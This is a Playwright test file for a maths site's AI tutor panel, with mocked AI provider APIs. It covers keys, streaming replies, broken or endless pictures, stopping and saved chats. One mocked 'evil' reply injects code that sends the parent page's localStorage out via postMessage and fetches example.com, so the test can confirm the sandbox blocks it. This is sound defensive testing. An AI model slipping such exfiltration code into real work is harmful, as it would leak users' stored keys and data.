// node test/ask.mjs [out dir] [phone|desk]   The Ask panel in a real browser, with the AI companies played by this script: every company, a picture that passes, one that is mended, one that never ends, a bad key, stopping, saving, coming back.
import { chromium } from 'playwright'; import http from 'node:http'; import { once } from 'node:events'; import fs from 'node:fs'; import assert from 'node:assert/strict';
const site = process.env.SITE ?? new URL('../site', import.meta.url).pathname, [out, only] = process.argv.slice(2);
if (out) fs.mkdirSync(out, { recursive: true });
// Serves the site with the headers the live one has.
const rules = fs.readFileSync(`${site}/_headers`, 'utf8').split(/\n(?=\/)/).map((b) => { const [path, ...l] = b.trim().split('\n'); return [path, l.map((x) => x.trim().split(/:\s(.*)/s).slice(0, 2))]; }), TYPES = { js: 'text/javascript', css: 'text/css', html: 'text/html', json: 'application/json' };
const server = http.createServer((q, r) => { const path = new URL(q.url, 'http://x').pathname, f = site + (path === '/' ? '/index.html' : path); for (const [p, l] of rules) if (p === path || p === '/*') for (const [k, v] of l) r.setHeader(k, v); try { const b = fs.readFileSync(f); r.setHeader('content-type', TYPES[f.split('.').pop()] ?? 'text/plain'); r.end(b); } catch { r.statusCode = 404; r.end(); } }).listen(0, '127.0.0.1');
await once(server, 'listening');
const home = process.env.URL_LIVE ?? `http://127.0.0.1:${server.address().port}/`;

const { SYSTEM, pictureIn } = await import('../site/ask/brief.js'); const GOOD = pictureIn(SYSTEM), fence = (c) => `\`\`\`picture\n${c}\n\`\`\``;
const STILL = "return { title: 'One arrow', view: [-3.2, 3.2, -2.4, 2.4], beats: [{ say: 'The number $2 + i$ is this arrow.' }], draw(g) { g.axes({ step: 1 }); g.arrow([0, 0], [2, 1], { c: 'blue' }); g.tex('2 + i', [2, 1], { c: 'blue', dy: -14 }); } };";
const WORDS = 'Take $5 \\cdot 0.3 = 1.5$ first.\n\nThen, on its own line:\n\n$$\\int_0^1 x^2\\,dx = \\frac13$$\n\n- **One** idea\n- `code` and *more*\n\nThat costs 5 dollars.';
const answerTo = (script, ask, body) => { script.asked.push(body);
  if (/number 3 of 3/.test(ask)) return fence('while (true) {}');
  if (/draw me|picture/i.test(ask) && /never ends/.test(ask)) return `Here it is.\n\n${fence('while (true) {}')}`; if (/checked|ran that picture/.test(ask)) return fence(GOOD);
  if (/broken/.test(ask)) return `Here it is.\n\n${fence(GOOD.replace('v.z, a)', 'v.nothing, a)'))}`;
  if (/evil/.test(ask)) return `Here.\n\n${fence(GOOD.replace('draw(g, at, v) {', "draw(g, at, v) { try { if (typeof parent !== 'undefined') parent.postMessage({ stole: String(parent.localStorage) }, '*'); } catch (e) {} try { fetch('https://example.com/?x=1').catch(() => {}); } catch (e) {}"))}`;
  if (/mixed/.test(ask)) return `The plan.\n\n1. **First.** An arrow.\n   $$z = 2 + i$$\n\n   ${fence(STILL).replaceAll('\n', '\n   ')}\n\n2. **Then.** It turns.\n   $$iz = 2i - 1$$\n\n${fence(GOOD.replace('v.z, a)', 'v.nothing, a)'))}\n\nWhat stays is its length.\n\n\`\`\`js\nlet only = 'words';\n\`\`\`\n\n${fence('while (true) {}')}\n\nThe end.`;
  if (/wide/.test(ask)) return `Here:\n\n$$a_1x_1 + a_2x_2 + a_3x_3 + a_4x_4 + a_5x_5 + a_6x_6 + a_7x_7 + a_8x_8 + a_9x_9 + a_{10}x_{10} + a_{11}x_{11} + a_{12}x_{12} = b$$\n\n\`\`\`py\nfor i in range(100): print('a line of code that is a good deal wider than any phone', i)\n\`\`\``;
  return /draw/i.test(ask) ? `An arrow turns.\n\n${fence(GOOD)}` : WORDS; };
const sse = (events) => events.map((e) => `${e.type ? `event: ${e.type}\n` : ''}data: ${typeof e === 'string' ? e : JSON.stringify(e)}\n\n`).join(''), pieces = (t) => t.match(/[\s\S]{1,40}/g);
async function play(page, script) {
  const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' }, json = (r, status, x) => r.fulfill({ status, headers: cors, contentType: 'application/json', body: JSON.stringify(x) });
  await page.route(/api\.anthropic\.com|api\.openai\.com|generativelanguage/, async (r) => {
    const q = r.request(), url = q.url(); if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: cors });
    const auth = `${q.headers()['x-api-key'] ?? ''}${q.headers().authorization ?? ''}`; if (/bad/.test(auth)) return json(r, 401, { type: 'error', error: { type: 'authentication_error', message: 'invalid x-api-key' } });
    if (/models/.test(url)) return json(r, 200, /anthropic/.test(url) ? { data: [{ type: 'model', id: 'claude-opus-5-6', display_name: 'Claude Opus 5.6', created_at: '2026-10-01T00:00:00Z' }, { type: 'model', id: 'claude-sonnet-5-6', display_name: 'Claude Sonnet 5.6', created_at: '2026-10-01T00:00:00Z' }], has_more: false, first_id: 'a', last_id: 'b' } : { object: 'list', data: (/openai\.com/.test(url) ? ['gpt-6.2-sol', 'gpt-6-luna', 'gpt-image-9'] : ['models/gemini-4-hydrogen', 'models/gemini-embedding-9']).map((id) => ({ id, object: 'model', created: 1 })) });
    const body = q.postDataJSON(), list = body.messages ?? body.input, last = list.at(-1).content, ask = (typeof last === 'string' ? last : last[0].text).split('</screen>').pop();
    // Hold the mock response until Stop is observed, even on a busy test machine.
    if (/slow/.test(ask) && script.hold) {
      await script.hold;
      return r.abort('aborted').catch(() => {});
    }
    const t = answerTo(script, ask, body), send = (events) => r.fulfill({ status: 200, headers: cors, contentType: 'text/event-stream', body: sse(events) }).catch(() => {});
    if (/anthropic/.test(url)) return send([{ type: 'message_start', message: { id: 'm', type: 'message', role: 'assistant', model: body.model, content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 1, output_tokens: 1 } } }, { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } }, ...pieces(t).map((x) => ({ type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: x } })), { type: 'content_block_stop', index: 0 }, { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 9 } }, { type: 'message_stop' }]);
    if (/responses/.test(url)) return send([...pieces(t).map((x, i) => ({ type: 'response.output_text.delta', delta: x, item_id: 'i', output_index: 0, content_index: 0, sequence_number: i })), { type: 'response.completed', response: { id: 'r', output: [] }, sequence_number: 999 }]);
    return send([...pieces(t).map((x) => ({ id: 'c', object: 'chat.completion.chunk', choices: [{ index: 0, delta: { content: x } }] })), { id: 'c', object: 'chat.completion.chunk', choices: [{ index: 0, delta: {}, finish_reason: 'stop' }] }, '[DONE]']);
  });
}

const browser = await chromium.launch({ channel: 'chrome' });
async function run([kind, part]) {
  let errors = [], page = null; try { await go(kind, part, (e, p) => { errors = e; page = p; }); } catch (e) { console.log(kind, part, 'FAILED; the browser said:', errors); if (out) await page?.screenshot({ path: `${out}/${kind}-${part}-failed.png` }).catch(() => {}); throw e; }
}
async function go(kind, part, share) {
  const phone = kind === 'phone', ctx = await browser.newContext({ viewport: phone ? { width: 390, height: 844 } : { width: 1360, height: 820 }, colorScheme: process.env.SCHEME ?? (phone ? 'light' : 'dark'), hasTouch: phone, isMobile: phone }), page = await ctx.newPage(), errors = [], told = [];
  share(errors, page); page.on('pageerror', (e) => errors.push(e.message)); page.on('console', (m) => m.type() === 'error' && !/401|favicon|example\.com/.test(m.text()) && errors.push(m.text())); page.on('request', (r) => /example\.com/.test(r.url()) && told.push(r.url()));
  page.setDefaultTimeout(9000); const script = { asked: [] }; await play(page, script); const shot = async (n) => { if (out) { await page.waitForTimeout(250); await page.screenshot({ path: `${out}/${kind}-${n}.png` }); } };
  const ask = async (t) => { await page.fill('#ask-words', t); await page.keyboard.press('Enter'); }, done = (n) => page.waitForFunction((k) => document.querySelectorAll('.thread:not([hidden]) .answer').length === k && !document.querySelector('.state'), n, { timeout: 45000 }), film = (i = -1) => page.frameLocator('iframe.player').nth(i);
  const steady = async () => { const x = await page.evaluate(() => [document.documentElement.scrollWidth - innerWidth, (() => { const t = document.querySelector('.tutor'), r = t.getBoundingClientRect(); return r.right - innerWidth; })()]); assert.ok(x[0] <= 0 && x[1] <= 1, `sideways ${x}`); };

  const back = '.tutor header .tool:first-child', leave = phone ? back : '.tutor header .wide', settings = () => page.click('.tutor header [aria-label="AI settings"]');
  // The learner's own words are at the top of the conversation, and what follows doesn't move them.
  const pinned = async (what) => { await page.waitForTimeout(300); const y = await page.evaluate(() => { const t = document.querySelector('.thread'), y = [...t.querySelectorAll('.you')].at(-1).getBoundingClientRect().top - t.getBoundingClientRect().top; return y; }); assert.ok(Math.abs(y - 20) < 2, `${what}: the question is at ${y}`); };
  // A new picture is all in view, with its words and its controls.
  const whole = async (what) => { await page.waitForTimeout(500); const [above, below] = await page.evaluate(() => { const t = document.querySelector('.thread').getBoundingClientRect(), p = [...document.querySelectorAll('.painted')].at(-1).getBoundingClientRect(); return [p.top - t.top, t.bottom - p.bottom]; }); assert.ok(above >= 0 && below >= 0 && (Math.abs(above - 12) < 2 || (await page.evaluate(() => { const t = document.querySelector('.thread').getBoundingClientRect(), y = [...document.querySelectorAll('.you')].at(-1).getBoundingClientRect(); return y.top >= t.top; }))), `${what}: ${above} above, ${below} below`); };
  // Words and pictures in turn: a still one inside a step, one that has to be mended, and one that never works. What works is kept, in its place, and the learner reads from the top.
  async function mixed(n) {
    const before = script.asked.length; await ask('Something mixed'); await done(n + 1); await pinned('mixed'); const last = page.locator('.answer').last();
    assert.deepEqual(await last.evaluate((a) => [...a.children].map((x) => x.className)), ['words', 'painted', 'words', 'painted', 'words', 'trouble', 'words']);
    assert.deepEqual(await last.locator('ol').evaluateAll((l) => l.map((x) => x.start)), [1, 2]); assert.match(await last.locator('pre').textContent(), /only = 'words'/);
    // One was mended, and one was tried three times: three more questions, each about one picture.
    const asked = script.asked.slice(before + 1).map((b) => b.messages.at(-1).content); assert.equal(asked.length, 3); assert.equal(asked.filter((t) => /number 2 of 3, “Multiplying by i/.test(t)).length, 1); assert.equal(asked.filter((t) => /number 3 of 3/.test(t)).length, 2);
    const still = page.frameLocator('.turn:last-child .player').first(), film2 = page.frameLocator('.turn:last-child .player').nth(1); await still.locator('canvas').waitFor(); await film2.locator('canvas').waitFor(); await shot('6-mixed');
    assert.equal(await still.locator('.play button').nth(1).isVisible(), false, 'a still picture has nothing to play'); assert.equal(await still.locator('.time').isVisible(), false); assert.ok(await still.locator('.mark-up').isVisible());
    // A moving one waits until it is seen.
    const toggle = film2.locator('.play button').nth(1), box = async () => { const [f, t] = [await page.locator('.turn:last-child .player').nth(1).boundingBox(), await page.locator('.thread:not([hidden])').boundingBox()]; return (Math.min(f.y + f.height, t.y + t.height) - Math.max(f.y, t.y)) / f.height; };
    if ((await box()) < 0.5) assert.equal(await toggle.getAttribute('title'), 'Play', 'not played unseen'); await page.locator('.turn:last-child .player').nth(1).evaluate((e) => e.scrollIntoView({ block: 'center' })); await page.waitForTimeout(500); assert.equal(await toggle.getAttribute('title'), 'Pause', 'plays once it is seen'); await shot('6-mixed-film'); await steady();
  }
  async function lesson() {
  await shot('0-closed');
  await page.click('.ask-ai'); await page.waitForSelector('#ask-key'); assert.match(await page.textContent('.why'), /this lesson/); await shot('1-key'); await steady();
  await page.fill('#ask-key', 'who knows'); await page.click('.keyform .go'); assert.equal(await page.locator('.whose button').count(), 3); await shot('2-whose'); assert.equal(script.asked.length, 0);
  await page.fill('#ask-key', 'sk-ant-bad'); await page.click('.keyform .go'); await page.waitForFunction(() => /didn’t accept/.test(document.querySelector('.keyform .bad')?.textContent)); await shot('2-bad-key');
  await page.fill('#ask-key', 'sk-ant-good'); await page.keyboard.press('Enter'); await page.waitForSelector('.below:not([hidden])'); await shot('3-empty');
  // Working is laid out in steps, with each formula and the words after it inside its step.
  const steps = await page.evaluate(async () => { const { rich } = await import('./ask/rich.js'), d = document.createElement('div'); d.append(...rich('Plan for $x$.\n\n1. **Take $5$ away.** It is in the way of $3x$.\n   $$3x = 15$$\n   So $x$ is a third of $15$, no more.\n\n2. **Divide.** By $3$.\n$$\n\\begin{aligned} x &= 15/3 \\\\ &= 5 \\end{aligned}\n$$\n\nSo $x = 5$.')); return { ol: d.querySelectorAll('ol').length, li: [...d.querySelectorAll('li')].map((l) => [l.querySelectorAll('.display').length, l.querySelectorAll('.tex').length]), text: d.textContent, ends: [...d.querySelectorAll('.tex')].filter((e) => /[.,]$/.test(e.textContent)).length }; });
  assert.deepEqual([steps.ol, steps.li], [1, [[1, 4], [1, 1]]], JSON.stringify(steps)); assert.ok(!/\[object|\$/.test(steps.text), steps.text); assert.equal(steps.ends, 5, 'full stops stay with their maths');
  // Code stands in a block of its own with its indentation, inside a step too, and is coloured without losing a letter.
  const code = await page.evaluate(async () => { const { rich } = await import('./ask/rich.js'), { coloured } = await import('./ask/code.js'), d = document.createElement('div'), t = "int main(void) {\n  /* two\n     lines */\n  char c = 'x'; // it's\n  return puts(\"a # b\") + 0x1F;\n}"; d.append(...rich(`1. **Read it.** Here:\n   \`\`\`c\n${t.replace(/^/gm, '   ')}\n   \`\`\`\n2. **Next.** Done.`)); const kinds = (k) => [...d.querySelectorAll(k)].map((x) => x.textContent), all = ['python', 'c', 'cpp', 'java', 'js', 'rust', 'go', 'sql', 'bash', 'asm', 'none'].filter((l) => { const s = `${t}\nlet s: &'a str = 'b'; # x\n-- y ; z`, e = document.createElement('p'); e.append(...coloured(s, l)); return e.textContent !== s; }); return { same: d.querySelector('pre').textContent === t, starts: [...d.querySelectorAll('ol')].map((o) => o.start), keys: kinds('.c-key'), notes: kinds('.c-note').length, text: kinds('.c-text'), num: kinds('.c-num'), name: kinds('.c-name'), all }; });
  assert.deepEqual(code, { same: true, starts: [1, 2], keys: ['int', 'void', 'char', 'return'], notes: 2, text: ["'x'", '"a # b"'], num: ['0x1F'], name: ['main', 'puts'], all: [] });
  assert.equal(await page.locator('.offers.opening button').count(), 3); if (phone) { assert.ok(await page.isVisible('.asked :is(img, canvas)')); assert.equal(await page.locator('.lesson .play button').nth(1).getAttribute('title'), 'Play', 'the lesson waits'); }
  await ask('Why?'); await done(1); assert.equal(await page.locator('.answer li').count(), 2); assert.ok(await page.locator('.answer .katex').count() >= 2); await shot('4-words'); await steady(); await pinned('words');
  { const b = script.asked.at(-1); assert.equal(b.model, 'claude-sonnet-5-6'); assert.match(b.messages.at(-1).content, /^<screen>\nLesson: [\s\S]*<\/screen>\n\nWhy\?$/); }
  await page.click('.offers button:nth-child(3)'); await page.waitForSelector('.making:not([hidden])'); assert.ok((await page.locator('.making').boundingBox()).height > 200); await shot('5-drawing'); await done(2); await film().locator('canvas').waitFor(); await page.waitForTimeout(700); await shot('5-picture'); await steady(); await whole('a picture');
  assert.equal(await film().locator('.hands label').count(), 0); assert.ok((await film().locator('.say[aria-live]').textContent()).length > 20);
  // Its speed: the choices fit in the picture's own box, and the page remembers what was picked.
  await film().locator('.pace').scrollIntoViewIfNeeded(); await film().locator('.pace').click(); await page.waitForTimeout(250); await shot('6-speed');
  { const [x, y, r, b, w, t, all] = await film().locator('.paces').evaluate((e) => { const z = e.getBoundingClientRect(); return [z.left, z.top, z.right, z.bottom, innerWidth, innerHeight, e.scrollHeight <= e.clientHeight]; }); assert.ok(x >= 0 && y >= 0 && r <= w && b <= t && all, `the speeds are cut off: ${[x, y, r, b, w, t]}`); }
  await film().locator('.paces button', { hasText: /^0.5×$/ }).click(); await page.waitForFunction(() => localStorage.getItem('overlearn-pace') === '0.5' && document.querySelector('.lesson .pace').textContent === '0.5×'); assert.equal(await film().locator('.pace').textContent(), '0.5×');
  await film().locator('.pace').click(); await film().locator('.pace').press('Escape').catch(() => {}); await page.waitForTimeout(200); assert.ok(await page.isVisible('.tutor'), 'Escape puts away the speeds, not the chat'); assert.equal(await film().locator('.paces:popover-open').count(), 0);
  if (phone) assert.equal(await film().locator('.grow').isVisible(), false); else { const grow = film().locator('.grow'); await grow.scrollIntoViewIfNeeded(); await page.waitForTimeout(100); await grow.click(); await page.waitForTimeout(200); assert.equal(await page.locator(".painted.big").count(), 1, "enlarges"); await shot('6-big'); await page.keyboard.press('Escape'); assert.equal(await page.locator('.painted.big').count(), 0); }
  await ask('Draw a broken one'); await done(3); assert.match(script.asked.at(-1).messages.at(-1).content, /ran that picture/); await film().locator('canvas').waitFor();
  await ask('Draw an evil one'); await done(4); await film().locator('canvas').waitFor(); await page.waitForTimeout(500); assert.deepEqual(told, [], 'the picture reached the network');
  await mixed(4);
  // Only the pictures of the last answer that has any are told in full, or the last two.
  await ask('And now?'); await done(6); await pinned('the fifth'); assert.equal(JSON.stringify(script.asked.at(-1).messages).split("```picture").length - 1, 2); assert.match(JSON.stringify(script.asked.at(-1).messages), /An earlier picture stood here/);
  // An answer kept as it used to be, words and then one picture, is still there.
  await page.evaluate(() => new Promise((ok, no) => { const o = indexedDB.open('overlearn-ask', 1); o.onerror = no; o.onsuccess = () => { const x = o.result.transaction('chats', 'readwrite'), st = x.objectStore('chats'), g = st.getAll(); g.onsuccess = () => { const c = g.result[0], t = c.turns.filter((y) => y.who === 'ai')[1]; [t.text, t.picture] = t.said; delete t.said; if (!t.picture.code) no('no picture'); st.put(c); }; x.oncomplete = ok; x.onerror = no; }; }));
  await page.reload(); await page.waitForSelector('#ask-words'); await done(6); await film().locator('canvas').waitFor(); assert.equal(await film().locator('.play button').nth(1).getAttribute('title'), 'Replay', 'a kept picture rests at its end'); await shot('7-back');
  await page.click('.tutor header [aria-label=Chats]'); await page.waitForSelector('.history-list .row');
  assert.equal(await page.locator('.history-list .row').count(), 1);
  await shot('7-chats'); await page.click('.tutor .spans button:has-text("Pictures")'); assert.equal(await page.locator('.saved li').count(), 5); await page.waitForSelector('.saved img'); await shot('8-saved');
  await page.locator('.saved .tool').nth(1).click(); await page.waitForSelector('.gone'); await shot('8-removed'); await page.click('.gone button'); assert.equal(await page.locator('.saved .row').count(), 5, 'Undo brings it back');
  await page.locator('.saved .row').last().click(); await page.waitForTimeout(500); assert.ok(await page.evaluate(() => { const c = document.querySelector('.painted').getBoundingClientRect(), t = document.querySelector('.thread:not([hidden])').getBoundingClientRect(); return Math.abs(c.top - t.top - 12) < 4; }), 'opens at the picture');
  }
  async function question() {
  // A question: asking first counts for half, a new question starts a new chat, a typed answer survives.
  await connect(0, 'sk-ant-good'); if (phone) { await page.goBack(); await page.waitForFunction(() => document.querySelector('.tutor').hidden); assert.ok(await page.isVisible('.lesson'), 'the phone\'s Back only leaves the chat'); await page.waitForTimeout(100); } await page.evaluate(() => { location.hash = '#practice'; }); await page.waitForSelector('.work .ask-ai'); if (phone || !(await page.isVisible('.tutor'))) await page.click('.ask-ai');
  await page.waitForSelector('.counts:not([hidden])'); assert.equal(await page.locator('.thread .answer').count(), 0); assert.equal(await page.isVisible('.asked'), phone, 'the question is shown where the panel covers it');
  await page.waitForTimeout(350); if (phone) { assert.ok(await page.evaluate(() => { const t = document.querySelector('.tutor').getBoundingClientRect(); return t.top === 0 && Math.abs(t.bottom - innerHeight) < 1; }), 'a whole page'); assert.ok(await page.evaluate(() => { const f = document.querySelector('.work .field .ask, .work .field h1'), a = document.querySelector('.asked'); return !f || a.textContent.includes(f.textContent) || a.textContent.length > 40; }), 'the question itself, not its name'); assert.equal(await page.evaluate(() => document.querySelector('.tutor').getAttribute('role')), 'dialog'); }
  // The question is whole, and part of the conversation: it scrolls away with it and nothing of it stays on top.
  if (phone) { assert.deepEqual(await page.evaluate(() => { const a = document.querySelector('.thread > .asked'); return [a.scrollHeight - a.clientHeight <= 1, document.querySelector('.thread').scrollTop]; }), [true, 0]); assert.equal(await page.getAttribute(back, 'title'), 'Close', 'an arrow takes the chat down'); }
  await shot('9-question'); { const y = await page.evaluate(() => [...document.querySelectorAll('.work .copy .icon')].map((x) => x.getBoundingClientRect().top)); assert.ok(phone || Math.abs(y[0] - y[1]) < 0.6, `icons at ${y}`); }
  if (phone) { await page.setViewportSize({ width: 390, height: 420 }); await page.fill('#ask-words', 'A longer thought\nthat takes\nthree lines'); await shot('9-keyboard'); await steady(); await page.setViewportSize({ width: 390, height: 844 }); }
  let release;
  script.hold = new Promise((resolve) => { release = resolve; });
  await ask('slow one, please'); await page.waitForSelector('.composer [title=Stop]'); await shot('10-waiting'); await page.click('.composer [title=Stop]'); await page.waitForSelector('.thread .trouble'); assert.ok(await page.isHidden('.counts')); await shot('10-stopped');
  // What was never answered makes way for the next question.
  await ask('slow one, again'); await page.waitForSelector('.composer [title=Stop]'); await page.click('.composer [title=Stop]'); await page.waitForSelector('.thread .trouble'); assert.equal(await page.locator('.you').count(), 1);
  release(); script.hold = null;
  await page.click('.again [aria-label="Try again"]'); await done(1); await shot('11-answered'); await steady(); await pinned('answered');
  { const m = script.asked.at(-1).messages; assert.equal(m.length, 1); assert.match(m[0].content, /I haven't answered yet/); }
  if (phone) {
    const above = await page.evaluate(() => document.querySelector('.thread').getBoundingClientRect().top - document.querySelector('.asked').getBoundingClientRect().bottom); assert.ok(above > -1, `the question still shows by ${-above}`);
    await page.click(back); await page.waitForFunction(() => document.querySelector('.tutor').hidden); await page.waitForTimeout(350); assert.ok(await page.isVisible('.work .field'), 'the question is under it'); await shot('11-taken-down'); await page.click('.ask-ai'); await page.waitForTimeout(350); await pinned('opened again');
    await page.evaluate(() => { document.querySelector('.thread').scrollTop = 0; }); await shot('11-scrolled-up'); assert.doesNotMatch(await page.textContent('.asked'), /\[object|undefined/);
  }
  await ask('Something wide'); await done(2); await shot('11-wide'); await steady(); assert.ok(await page.locator('.cut').count() >= 1, 'a cut edge fades');
  }
  async function companies() {
  // The two other companies.
  await connect(1, 'sk-proj-good'); await ask('Draw it'); await done(1); assert.equal(script.asked.at(-1).model, 'gpt-6.2-sol');
  await connect(2, 'AIzaGood'); await ask('Hello'); await done(2); assert.equal(script.asked.at(-1).model, 'gemini-4-hydrogen');
  await settings(); assert.equal(await page.locator('.keys-kept li').count(), 2); await shot('12-model'); await page.locator('.keys-kept .tool').last().click(); await shot('12-removed'); await page.click('.gone button'); assert.equal(await page.locator('.keys-kept [aria-pressed=true]').textContent(), 'Gemini', 'Undo keeps the one in use'); await page.click(back);
  await ask('Draw a picture that never ends'); await done(3); await shot('12-trouble');
  await page.evaluate(() => { location.hash = '#skills'; }); await page.waitForFunction(() => document.querySelector('.tutor').hidden); await page.waitForSelector('#chats'); await shot('13-skills'); await page.click('#key'); await page.waitForSelector('.keys-kept'); assert.equal(await page.getAttribute('#key', 'aria-expanded'), 'true'); await shot('13-key-from-skills'); await page.click(leave); assert.equal(await page.getAttribute('#key', 'aria-expanded'), 'false'); await page.waitForTimeout(100);
  await page.click('#chats'); await page.waitForSelector('.history-list .row'); await page.click('.tutor .spans button:has-text("Pictures")'); await page.waitForSelector('.saved img'); await shot('14-saved-from-skills'); await page.locator('.saved .row').first().click(); await film().locator('canvas').waitFor(); await steady(); await shot('15-reopened'); assert.match(await page.textContent('.tutor .name'), /two arrows/);
  // Back from the key leads to the chat it was opened from, and only then to the list.
  await settings(); if (phone) await page.goBack(); else await page.click(back); await page.waitForFunction(() => /two arrows/.test(document.querySelector('.tutor .name').textContent)); await page.waitForTimeout(100); await page.click(back); await page.waitForSelector('.saved'); await page.click('.tutor .spans button:first-child'); await shot('16-chats'); await page.click(leave); await page.waitForSelector('.tutor', { state: 'hidden' }); await page.waitForTimeout(100);
  // With the last key gone, the page says again what a key is for.
  await page.click('#key'); for (const n of [1, 0]) { await page.locator('.keys-kept .row').first().waitFor(); await page.locator('.keys-kept li:has(.row) .tool').first().click(); assert.equal(await page.locator('.keys-kept .row').count(), n); } assert.ok(await page.isVisible('#ask-key')); assert.equal(await page.locator('.get a').count(), 3); await shot('17-no-key');
  }
  await page.goto(`${home}#lesson-linear-algebra-3`); await page.waitForSelector('.lesson .ask-ai'); const connect = async (n, key) => { if (!(await page.isVisible('.tutor'))) await page.click('.ask-ai'); if (!(await page.isVisible('#ask-key'))) await settings(); await page.fill('#ask-key', key); await page.click('.keyform .go'); await page.waitForSelector('.below:not([hidden])'); };
  const parts = { lesson, question, companies }; await parts[part](); assert.deepEqual(errors, []); console.log(kind, part, 'passes'); await ctx.close();
}
try { for (const r of await Promise.allSettled(['phone', 'desk'].filter((k) => !only || k === only).flatMap((k) => ['lesson', 'question', 'companies'].map((p) => [k, p])).map(run))) if (r.status === 'rejected') throw r.reason; } catch (e) { console.error(e); process.exitCode = 1; } finally { await browser.close(); server.close(); }
